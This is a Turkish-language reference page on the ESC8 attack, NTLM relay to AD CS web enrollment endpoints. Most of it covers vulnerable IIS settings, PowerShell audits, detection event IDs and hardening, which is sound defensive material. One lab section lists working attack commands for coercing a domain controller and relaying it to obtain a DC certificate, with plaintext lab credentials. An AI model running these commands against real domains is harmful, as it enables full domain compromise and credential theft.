# ESC8 — NTLM Relay ile AD CS Web Enrollment İstismarı

---

## Genel Bakış ve Teknik Mekanizma

Active Directory Certificate Services (AD CS), standart DCOM/RPC tabanlı sertifika kayıt arayüzlerine ek olarak istemcilerin web üzerinden veya etki alanı dışındaki cihazların sertifika alabilmesi için IIS (*Internet Information Services*) üzerinde çalışan HTTP/HTTPS tabanlı kayıt uç noktaları sunar:

- **Certification Authority Web Enrollment (`/certsrv/`):** Klasik ASP tabanlı web arayüzüdür (`certfnsh.asp`, `certcarc.asp`, `certnew.cer`).
- **Certificate Enrollment Web Service — CES (`/<CA-Adı>_CES_Kerberos/` veya `ADPolicyProvider_CEP_*`):** WCF/SOAP tabanlı web kayıt hizmetidir.
- **Network Device Enrollment Service — NDES (`/certsrv/mscep/mscep.dll`):** Ağ cihazları için SCEP protokolü uç noktasıdır.

**ESC8**, bu HTTP tabanlı AD CS kayıt uç noktalarının **NTLM kimlik doğrulamasını kabul etmesi** ve kimlik doğrulama oturumunu aktarma (*relay*) saldırılarına karşı koruyan mekanizmaların eksik olması durumunda ortaya çıkar.

Teknik olarak SMB protokolünde **SMB Signing**, LDAP protokolünde ise **LDAP Signing / Channel Binding** kimlik doğrulama aktarımını engelleyebilirken; HTTP protokolünde varsayılan olarak oturum imzalama zorunluluğu yoktur. IIS üzerinde NTLM etkinleştirildiğinde:

1. Düz **HTTP (TCP/80)** üzerinden erişim açıksa, herhangi bir kanal bağlaması (*Channel Binding*) yapılamadığından NTLM kimlik doğrulaması doğrudan kayıt uç noktasına aktarılabilir.
2. **HTTPS (TCP/443)** etkin olsa dahi IIS'te **Extended Protection for Authentication (EPA)** özelliği `Require` (zorunlu) olarak yapılandırılmamışsa, TLS tüneli sonlandırılıp yeniden kurularak NTLM kimlik doğrulaması yine de aktarılabilir.
3. Active Directory ortamındaki sunucu veya Domain Controller makine hesapları (`DC$`), çeşitli RPC zorlama (*authentication coercion*) mekanizmaları nedeniyle bir hedefe NTLM kimlik doğrulaması yapmaya yönlendirildiğinde, bu kimlik doğrulama IIS'teki AD CS Web Enrollment uç noktasına iletilerek ilgili makine veya kullanıcı adına geçerli bir kimlik doğrulama sertifikası talep edilebilir.

---

## Zafiyet Koşulları ve Kritik Bayraklar / İzinler

ESC8 riskinin oluşması için IIS, ağ ve AD CS katmanlarında aşağıdaki koşulların bir arada bulunması gerekir:

1. **HTTP Tabanlı AD CS Kayıt Rolünün Kurulu Olması:** CA sunucusunda veya ayrı bir IIS sunucusunda `ADCS-Web-Enrollment` (`/certsrv/`), CES veya NDES rollerinden en az birinin aktif olması.
2. **IIS Üzerinde NTLM Kimlik Doğrulamasının Etkin Olması:** Windows Authentication sağlayıcıları (`providers`) listesinde `NTLM` veya `Negotiate` (NTLM'e geri düşebilen) bulunması.
3. **HTTPS ve/veya EPA Eksikliği:**
   - `/certsrv` sanal dizininde `sslFlags` içinde `Ssl` zorunluluğunun olmaması (TCP/80 üzerinden erişim), **VEYA**
   - HTTPS aktif olsa bile `extendedProtection` ayarının `tokenChecking="None"` veya `Allow` (zorunlu olmayan) konumda bırakılması.
4. **Otomatik Onaylı Hedef Sertifika Şablonu:** Hedef kimliğin (ör. Domain Controller'lar için `DomainController`, iş istasyonları/sunucular için `Machine`, kullanıcılar için `User`) `Enroll` iznine sahip olduğu, kimlik doğrulama EKU'su taşıyan ve yönetici onayı (`CT_FLAG_PEND_ALL_REQUESTS`) gerektirmeyen bir şablonun CA'da yayınlanmış olması.
5. **NTLM Kısıtlamasının Bulunmaması:** Etki alanında veya CA sunucusunda giden/gelen NTLM trafiğinin GPO ile engellenmemiş olması.

### Kritik IIS ve AD CS Yapılandırma Parametreleri

| Katman | Ayar / Yapılandırma Yolu | Zafiyetli Durum | Güvenli Durum |
| :--- | :--- | :--- | :--- |
| **IIS Kimlik Doğrulama** | `system.webServer/security/authentication/windowsAuthentication` → `enabled` | `true` (NTLM sağlayıcısı ile) | Rol gereksizse kaldırılmış; gerekliyse yalnızca `Negotiate:Kerberos` |
| **IIS Sağlayıcılar** | `windowsAuthentication/providers` | `Negotiate`, `NTLM` | Yalnızca `Negotiate:Kerberos` (`NTLM` kaldırılmış) |
| **IIS EPA (Channel Binding)** | `windowsAuthentication/extendedProtection` → `tokenChecking` | `None` veya `Allow` | `Require` (HTTPS ile birlikte zorunlu) |
| **IIS SSL Zorunluluğu** | `system.webServer/security/access` → `sslFlags` | `None` (HTTP/80 açık) | `Ssl` (ve HTTP/80 bağlaması kaldırılmış) |
| **Hedef Şablonlar** | `DomainController`, `KerberosAuthentication`, `Machine`, `User` | Yönetici onayı yok (`0x0`), Client Auth EKU mevcut | Web Enrollment sıkılaştırılmış veya kapatılmış |
| **AD CS Yayın Bilgisi** | `pKIEnrollmentService` → `msPKI-Enrollment-Servers` | `http://` uç noktaları listeleniyor | Yalnızca `https://` + EPA/Kerberos veya rol kaldırılmış |

---

## Mevcut Laboratuvar ve Operasyon Notları

### Hızlı Referans Akışı
```bash
// Added rogue DNS Record
bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA <KALI IP>

// Set Listener
impacket-ntlmrelayx \
  -t http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp \
  --adcs \
  --template DomainController \
  -smb2support

// Coercion
nxc smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam

// Kerberos Auth
certipy auth -pfx dc-jpq225.pfx -dc-ip 10.129.234.48
```

# Keşif (Reconnaissance)
```bash
certipy find -u 'user@domain.local' -p 'Password123' -dc-ip 10.10.10.10 -vulnerable

crackmapexec ldap 10.10.10.10 -u user -p Password123 -M adcs

curl -k http://10.10.10.10/certsrv/
```

# NTLM Relay Kurulumu
```bash
impacket-ntlmrelayx -t http://10.10.10.10/certsrv/certfnsh.asp -smb2support --adcs --template 'DomainController'
impacket-ntlmrelayx -t http://CA.domain.local/certsrv/certfnsh.asp -smb2support --adcs --template 'Machine'
```

# NTLM Kimlik Doğrulaması Tetikleme
```bash
python3 PetitPotam.py -d domain.local -u user -p Password123 <attacker-ip> <DC-ip>

python3 Coercer.py coerce -u user -p Password123 -d domain.local -l <attacker-ip> -t <DC-ip>

python3 printerbug.py domain.local/user:Password123@<DC-ip> <attacker-ip>
```

# Kerberos Kimlik Doğrulaması Tetikleme
```bash
pip install krbrelayx

python3 krbrelayx.py --target http://CA.domain.local/certsrv/certfnsh.asp --adcs --template DomainController

python3 printerbug.py -no-ntlm domain.local/user:Password123@<DC-ip> <attacker-ip>
```

# Sertifika ile Kimlik Doğrulama
```bash
certipy auth -pfx dc.pfx -dc-ip 10.10.10.10

python3 gettgtpkinit.py -cert-pfx dc.pfx domain.local/DC$ dc.ccache

// WebDAV + Kerberos Coercion
crackmapexec smb 10.10.10.10 -u user -p Password123 -M webdav

python3 Coercer.py coerce -u user -p Password123 -d domain.local -l <attacker-ip> -t <DC-ip> --webdav
```


---

## Denetim ve Yapılandırma Kontrolü (Auditing)

### 1. IIS ve AD CS Web Enrollment Yapılandırmasının PowerShell ile Denetimi

CA veya Web Enrollment sunucusu üzerinde aşağıdaki PowerShell komutları çalıştırılarak HTTP/HTTPS zorunluluğu, NTLM sağlayıcı durumu ve Extended Protection for Authentication (EPA) ayarları denetlenebilir:

```powershell
# 1. AD CS Web Enrollment / CES / NDES rollerinin kurulu olup olmadığını kontrol etme
Get-WindowsFeature ADCS-Web-Enrollment, ADCS-Enroll-Web-Svc, ADCS-Enroll-Web-Pol, ADCS-Device-Enrollment |
    Select-Object Name, DisplayName, InstallState | Format-Table -AutoSize

# 2. IIS üzerinde /certsrv sanal dizini için SSL, Windows Auth, EPA ve NTLM sağlayıcı denetimi
Import-Module WebAdministration

$sites = @("IIS:\Sites\Default Web Site\certsrv")
foreach ($path in $sites) {
    if (Test-Path $path) {
        $sslFlags  = Get-WebConfigurationProperty -PSPath $path -Filter "system.webServer/security/access" -Name "sslFlags"
        $winAuth   = Get-WebConfigurationProperty -PSPath $path -Filter "system.webServer/security/authentication/windowsAuthentication" -Name "enabled"
        $epa       = Get-WebConfigurationProperty -PSPath $path -Filter "system.webServer/security/authentication/windowsAuthentication/extendedProtection" -Name "tokenChecking"
        $providers = (Get-WebConfigurationProperty -PSPath $path -Filter "system.webServer/security/authentication/windowsAuthentication/providers" -Name ".").Collection.value

        [PSCustomObject]@{
            VirtualDir        = $path
            SSLFlags          = $sslFlags
            WindowsAuth       = $winAuth.Value
            EPA_TokenChecking = $epa
            AuthProviders     = ($providers -join ", ")
            IsESC8Risk        = ($winAuth.Value -eq $true) -and (($sslFlags -notmatch "Ssl") -or ($epa -ne "Require")) -and ($providers -match "NTLM|Negotiate")
        }
    }
} | Format-Table -AutoSize

# 3. IIS site bağlamalarını (HTTP port 80 açık mı?) kontrol etme
Get-WebBinding -Name "Default Web Site" | Select-Object protocol, bindingInformation, sslFlags | Format-Table -AutoSize
```

### 2. `appcmd.exe` ve `certutil` ile Hızlı Doğrulama

```powershell
# IIS appcmd ile /certsrv kimlik doğrulama ve SSL ayarlarını listeleme
& "$env:SystemRoot\System32\inetsrv\appcmd.exe" list config "Default Web Site/certsrv" -section:system.webServer/security/authentication/windowsAuthentication
& "$env:SystemRoot\System32\inetsrv\appcmd.exe" list config "Default Web Site/certsrv" -section:system.webServer/security/access

# AD CS sanal dizin durumunu kontrol etme
certutil -vroot
```

### 3. Active Directory Üzerinden Web Enrollment ve CES Uç Noktalarının Denetimi

```powershell
# Enterprise CA nesnelerini ve yayınlanan web kayıt uç noktalarını (msPKI-Enrollment-Servers) listeleme
$configNC = (Get-ADRootDSE).configurationNamingContext
Get-ADObject -SearchBase "CN=Enrollment Services,CN=Public Key Services,CN=Services,$configNC" `
    -Filter { objectClass -eq "pKIEnrollmentService" } `
    -Properties displayName, dNSHostName, msPKI-Enrollment-Servers, certificateTemplates |
    Select-Object displayName, dNSHostName, @{N="EnrollmentServers";E={$_.'msPKI-Enrollment-Servers' -join "; "}} |
    Format-List
```

```bash
# Linux / ldapsearch ile pKIEnrollmentService kayıt sunucularını sorgulama
ldapsearch -x -H ldap://dc.domain.local \
  -D "auditor@domain.local" -W \
  -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(objectClass=pKIEnrollmentService)" \
  displayName dNSHostName msPKI-Enrollment-Servers
```

---

## Risk ve Etki Analizi

ESC8, herhangi bir sertifika şablonu yapılandırma hatası (`ESC1`–`ESC3` gibi) bulunmasa dahi **varsayılan Windows AD CS şablonları** (`DomainController`, `KerberosAuthentication`, `Machine`, `User`) üzerinden doğrudan **Domain Compromise** ile sonuçlanabilen yüksek etkili bir mimari zafiyettir:

- **Domain Controller Kimliğine Bürünme:** Bir Domain Controller'ın makine hesabı (`DC$`) zorlamalı kimlik doğrulama (*authentication coercion*) yoluyla NTLM oturumu başlatmaya yönlendirildiğinde ve bu oturum korunmasız `/certsrv/certfnsh.asp` uç noktasına aktarıldığında, CA ilgili DC adına geçerli bir `DomainController` sertifikası düzenler.
- **Kerberos PKINIT ve DCSync Etkisi:** Elde edilen DC sertifikasıyla KDC'den `DC$` adına Kerberos TGT alınabilir. Domain Controller makine hesapları varsayılan olarak Active Directory replikasyon izinlerine (`DS-Replication-Get-Changes` ve `DS-Replication-Get-Changes-All`) sahip olduğundan, etki alanındaki tüm kimlik bilgilerinin ele geçirilmesi riski doğar.
- **Yatay Hareket ve Ayrıcalıklı Kullanıcı Hedefleme:** Yalnızca DC'ler değil, kritik uygulama sunucuları (`Machine` şablonu) ve ayrıcalıklı yönetici hesapları (`User` şablonu) da aynı NTLM aktarım yüzeyi üzerinden hedeflenebilir.

---

## Tespit ve İzleme (Event ID'ler ve Loglama)

ESC8 saldırı zinciri birden fazla katmanda (IIS, AD CS, NTLM ve Kerberos) belirgin izler bırakır. Bu günlüklerin merkezi bir SIEM sisteminde korele edilmesi yüksek doğruluklu tespit sağlar.

| Event ID | Kaynak / Günlük | Olay Açıklaması | ESC8 Tespitindeki Rolü |
| :---: | :--- | :--- | :--- |
| **`4886`** | Security (AD CS) | CA bir sertifika talebi aldı. | Web Enrollment üzerinden (`DomainController` veya `Machine` şablonu için) olağandışı zamanlarda gelen talepleri gösterir. |
| **`4887`** | Security (AD CS) | CA bir sertifika talebini onayladı ve sertifika düzenledi. | Makine veya DC hesabı adına yeni sertifika düzenlendiğini doğrular. |
| **`4888`** | Security (AD CS) | CA bir sertifika talebini reddetti. | Yanlış şablon veya yetkisiz aktarım denemelerini izler. |
| **`4624`** | Security (CA / IIS) | Hesap başarıyla oturum açtı (`Logon Type 3`, `AuthenticationPackageName: NTLM`). | Bir DC makine hesabının (`DC$`) CA/IIS sunucusuna **kendi IP adresi dışındaki bir kaynak IP'den** NTLM ile oturum açması en güçlü ESC8 göstergesidir. |
| **`4776`** | Security (DC) | Etki alanı denetleyicisi bir hesap için kimlik bilgilerini doğruladı (NTLM). | NTLM doğrulamasının hangi iş istasyonu/kaynak üzerinden geldiğini takip eder. |
| **`4768`** | Security (DC / Kerberos) | Kerberos TGT talep edildi. | Düzenlenen `DC$` sertifikasıyla PKINIT oturum açılmasını (`CertSerialNumber` / `CertThumbprint` dolu ve olağandışı istemci IP'si) tespit eder. |
| **`8001`–`8004`** | `Microsoft-Windows-NTLM/Operational` | Giden/gelen NTLM kimlik doğrulama denetim olayları. | Hangi sunucuların NTLM kullandığını ve DC'lerden beklenmedik hedeflere giden NTLM trafiğini izler. |
| **IIS W3SVC Log** | `%SystemDrive%\inetpub\logs\LogFiles\W3SVC1\` | HTTP `POST /certsrv/certfnsh.asp` ve `GET /certsrv/certnew.cer` istekleri. | `cs-username` alanında bir Domain Controller (`DOMAIN\DC$`) bulunurken `c-ip` (istemci IP) alanının DC'ye ait olmaması doğrudan NTLM Relay kanıtıdır. |

### SIEM Korelasyon Kuralları İçin Öneriler
1. **IIS IP / Kimlik Uyuşmazlığı:** IIS loglarında `cs-uri-stem` `/certsrv/certfnsh.asp` iken `cs-username` bir Domain Controller (`*$`) ve `c-ip` bilinen Domain Controller IP listesi dışındaysa **Kritik** alarm üretilmelidir.
2. **Beklenmedik NTLM + Sertifika Zinciri:** CA sunucusunda `DC$` için NTLM `Event ID 4624` (Type 3) → ardından saniyeler içinde `Event ID 4886` / `4887` (`DomainController` şablonu) → ardından DC üzerinde yabancı bir IP'den `Event ID 4768` (PKINIT) korelasyonu ESC8 istismarını yüksek kesinlikle yakalar.

---

## Sıkılaştırma ve İyileştirme (Hardening & Remediation)

### 1. Kullanılmıyorsa Web Enrollment / CES / NDES Rollerini Kaldırma (En Güçlü Çözüm)
Birçok Active Directory ortamında istemciler sertifikalarını zaten GPO AutoEnrollment (DCOM/RPC) üzerinden alır ve `/certsrv/` arayüzüne ihtiyaç duyulmaz. Kullanılmıyorsa rol tamamen kaldırılmalıdır:

```powershell
# AD CS Web Enrollment rolünü kaldırma
Uninstall-WindowsFeature -Name ADCS-Web-Enrollment
```

### 2. IIS Üzerinde HTTPS ve Extended Protection for Authentication (EPA) Zorunlu Kılma
Web Enrollment kullanılmak zorundaysa, düz HTTP kapatılmalı ve TLS kanal bağlaması (EPA) zorunlu hale getirilmelidir:

```powershell
Import-Module WebAdministration

# 1. /certsrv sanal dizininde HTTPS (SSL) zorunluluğunu etkinleştirme
Set-WebConfigurationProperty -PSPath "IIS:\Sites\Default Web Site\certsrv" `
    -Filter "system.webServer/security/access" -Name "sslFlags" -Value "Ssl"

# 2. Extended Protection for Authentication (EPA) ayarını 'Require' yapma
Set-WebConfigurationProperty -PSPath "IIS:\Sites\Default Web Site\certsrv" `
    -Filter "system.webServer/security/authentication/windowsAuthentication/extendedProtection" `
    -Name "tokenChecking" -Value "Require"

# 3. Default Web Site üzerindeki güvensiz HTTP (port 80) bağlamasını kaldırma (varsa)
Remove-WebBinding -Name "Default Web Site" -Protocol "http" -Port 80

# 4. IIS servisini yeniden başlatma
iisreset
```

### 3. IIS Windows Authentication Sağlayıcılarından NTLM'i Kaldırma
Sadece Kerberos kimlik doğrulamasına izin vermek için `NTLM` ve düz `Negotiate` kaldırılıp `Negotiate:Kerberos` tanımlanmalıdır (ilgili IIS servis hesabı / makine hesabı için doğru `HTTP/<FQDN>` SPN kaydının mevcut olduğundan emin olun):

```powershell
Import-Module WebAdministration
$path = "IIS:\Sites\Default Web Site\certsrv"

# Mevcut sağlayıcıları temizleyip yalnızca Kerberos ekleme
Clear-WebConfiguration -PSPath $path -Filter "system.webServer/security/authentication/windowsAuthentication/providers"
Add-WebConfigurationProperty -PSPath $path `
    -Filter "system.webServer/security/authentication/windowsAuthentication/providers" `
    -Name "." -Value @{ value = "Negotiate:Kerberos" }
```

### 4. NTLM Kısıtlaması ve RPC Zorlama Yüzeylerini Azaltma
- **GPO ile NTLM Kısıtlama:** `Computer Configuration → Policies → Windows Settings → Security Settings → Local Policies → Security Options` altında:
  - `Network security: Restrict NTLM: Incoming NTLM traffic` → CA/IIS sunucusunda **Deny all accounts** (veya önce denetim için `Audit NTLM authentication in this domain`).
  - `Network security: Restrict NTLM: Outgoing NTLM traffic to remote servers` → Domain Controller'larda **Deny all** (test ve denetim sonrasında).
- **Zorlama (Coercion) Yüzeylerini Kapatma:** Domain Controller'larda gereksiz olan **Print Spooler (`Spooler`)** hizmetini devre dışı bırakın; MS-EFSRPC ve benzeri RPC arayüzlerini güncel güvenlik yamaları ve güvenlik duvarı / RPC filtreleriyle sınırlandırın.
- **SMB Signing ve LDAP Signing/Channel Binding:** Ortam genelinde SMB Signing ve LDAP Signing/Channel Binding zorunlu kılınarak diğer NTLM aktarım hedefleri de kapatılmalıdır.

---

## Özet Referans Tablosu

| Kategori | Değer / Referans |
| :--- | :--- |
| **Zafiyet Kodu** | ESC8 — AD CS HTTP Kayıt Uç Noktalarına NTLM Relay |
| **Etkilenen Uç Noktalar** | `/certsrv/certfnsh.asp` (Web Enrollment), CES (`*_CES_*`), NDES (`/certsrv/mscep/mscep.dll`) |
| **Kritik IIS Ayarları** | `windowsAuthentication` (`NTLM` sağlayıcısı), `extendedProtection tokenChecking="None"`, `sslFlags` (`Ssl` yok) |
| **Hedeflenen Varsayılan Şablonlar** | `DomainController`, `KerberosAuthentication`, `Machine`, `User` |
| **Temel Denetim Komutları** | `Get-WindowsFeature ADCS-Web-Enrollment`, `Get-WebConfigurationProperty` (`sslFlags`, `extendedProtection`, `providers`), `appcmd list config` |
| **Kritik Event ID'ler** | `4886`, `4887`, `4888`, `4624` (Type 3 NTLM), `4776`, `4768` (PKINIT), NTLM `8001`–`8004`, IIS W3SVC logları |
| **Temel İyileştirme** | Rolü kaldırma (`Uninstall-WindowsFeature ADCS-Web-Enrollment`) veya HTTPS + EPA (`Require`) + Yalnızca `Negotiate:Kerberos` + NTLM kısıtlama |
